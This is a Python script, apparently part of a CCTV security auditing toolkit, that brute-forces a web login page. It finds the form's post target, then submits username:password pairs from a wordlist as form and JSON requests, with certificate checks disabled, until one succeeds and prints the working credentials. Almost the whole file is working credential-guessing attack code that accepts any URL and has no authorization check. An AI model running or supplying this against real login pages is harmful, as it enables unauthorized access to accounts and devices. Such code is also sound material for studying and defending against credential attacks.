#!/usr/bin/env python3
"""
Simple Login Credential Finder
Paste your login page URL and it automatically finds the username and password
using the credentials wordlist.
"""

import os
import sys
import time
from urllib.parse import urljoin, urlparse
import requests

# Disable insecure HTTPS warnings
try:
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except Exception:
    pass

# Locate the wordlist file
SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
POSSIBLE_WORDLISTS = [
    os.path.join(SCRIPT_DIR, "cctv-security-auditor", "wordlists", "credentials.txt"),
    os.path.join(SCRIPT_DIR, "wordlists", "credentials.txt"),
    os.path.join(SCRIPT_DIR, "..", "cctv-security-auditor", "wordlists", "credentials.txt"),
    "/media/sf_scurity_tool/cctv-security-auditor/wordlists/credentials.txt",
    "/media/sf_scurity_tool/wordlists/credentials.txt",
]


def get_wordlist_path():
    for p in POSSIBLE_WORDLISTS:
        if os.path.isfile(p):
            return os.path.abspath(p)
    return POSSIBLE_WORDLISTS[0]


def get_session():
    """Create a session that bypasses environment proxies for localhost/lab testing."""
    s = requests.Session()
    s.trust_env = False
    s.proxies = {"http": None, "https": None}
    s.headers.update({"User-Agent": "Mozilla/5.0 (Security-Auditor/1.0)"})
    return s


def load_credentials(path):
    """Load username:password pairs from credentials.txt."""
    pairs = []
    if not os.path.isfile(path):
        return pairs
    with open(path, "r", encoding="utf-8", errors="replace") as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith("#"):
                continue
            if ":" in line:
                user, passwd = line.split(":", 1)
                pairs.append((user.strip(), passwd.strip()))

    # Deduplicate while preserving order
    seen = set()
    unique = []
    for pair in pairs:
        if pair not in seen:
            seen.add(pair)
            unique.append(pair)
    return unique


def find_post_endpoint(session, url):
    """Detect whether login form posts to an action URL or uses current URL."""
    try:
        resp = session.get(url, timeout=5, verify=False)
        import re
        match = re.search(r'<form[^>]*action\s*=\s*["\']([^"\']+)["\']', resp.text, re.IGNORECASE)
        if match:
            action = match.group(1).strip()
            if action and not action.startswith("#") and not action.startswith("javascript:"):
                return urljoin(url, action)
    except Exception:
        pass
    return url


def test_credential(session, post_url, username, password):
    """Try logging in with username & password."""
    # 1. Try standard Form POST (application/x-www-form-urlencoded)
    try:
        resp = session.post(
            post_url,
            data={"username": username, "password": password},
            timeout=5,
            verify=False,
            allow_redirects=False,
        )
        if resp.status_code == 200:
            lower = resp.text.lower()
            if '"status": "success"' in lower or '"success": true' in lower or "login successful" in lower:
                return True
            if "invalid" not in lower and "error" not in lower and "fail" not in lower:
                return True
        elif resp.status_code in (301, 302, 303, 307, 308):
            loc = resp.headers.get("Location", "").lower()
            if "login" not in loc and "error" not in loc:
                return True
    except Exception:
        pass

    # 2. Try JSON POST (application/json)
    try:
        resp = session.post(
            post_url,
            json={"username": username, "password": password},
            timeout=5,
            verify=False,
            allow_redirects=False,
        )
        if resp.status_code == 200:
            lower = resp.text.lower()
            if '"status": "success"' in lower or '"success": true' in lower or "login successful" in lower:
                return True
    except Exception:
        pass

    return False


def main():
    print()
    print("=" * 50)
    print("       SIMPLE LOGIN CREDENTIAL FINDER")
    print("=" * 50)
    print()

    # Get URL from argument or interactive prompt
    if len(sys.argv) > 1 and sys.argv[1].strip():
        url = sys.argv[1].strip()
        print(f"[*] Target URL: {url}")
    else:
        url = input("Paste login page URL (e.g. http://127.0.0.1:8000/): ").strip()

    if not url:
        print("[!] No URL provided. Exiting.")
        return

    if not url.startswith("http://") and not url.startswith("https://"):
        url = "http://" + url

    session = get_session()

    # Verify target is reachable
    print(f"\n[*] Connecting to {url} ...")
    try:
        check_resp = session.get(url, timeout=5, verify=False)
        print(f"[+] Page reachable (HTTP {check_resp.status_code})")
    except Exception as exc:
        print(f"[-] Could not connect to {url}")
        print(f"    Error: {exc}")
        return

    # Find where form submits
    post_url = find_post_endpoint(session, url)
    if post_url != url:
        print(f"[*] Detected form action: {post_url}")

    # Load wordlist
    wordlist_path = get_wordlist_path()
    if not os.path.isfile(wordlist_path):
        print(f"[-] Wordlist not found at: {wordlist_path}")
        return

    creds = load_credentials(wordlist_path)
    print(f"[+] Loaded {len(creds)} username/password pairs from credentials.txt")
    print("\n[*] Testing credentials...")
    print("-" * 50)

    found = []
    total = len(creds)

    for idx, (user, passwd) in enumerate(creds, 1):
        display_pass = passwd if passwd else "<empty>"
        # Live status on one line
        sys.stdout.write(f"\r[{idx}/{total}] Trying: {user} : {display_pass}          ")
        sys.stdout.flush()

        if test_credential(session, post_url, user, passwd):
            found.append((user, passwd))
            print(f"\n\n[>>> MATCH FOUND! <<<] {user} : {display_pass}\n")
            break  # Found! Stop scanning immediately

        time.sleep(0.04)

    print("\r" + " " * 55 + "\r", end="")
    print("-" * 50)

    if found:
        print("\n" + "=" * 50)
        print("         SUCCESS: CREDENTIALS DISCOVERED!")
        print("=" * 50)
        for user, passwd in found:
            print(f"\n   Username : {user}")
            print(f"   Password : {passwd}\n")
        print("=" * 50 + "\n")
    else:
        print("\n[-] Finished. No matching username and password found in wordlist.\n")


if __name__ == "__main__":
    main()
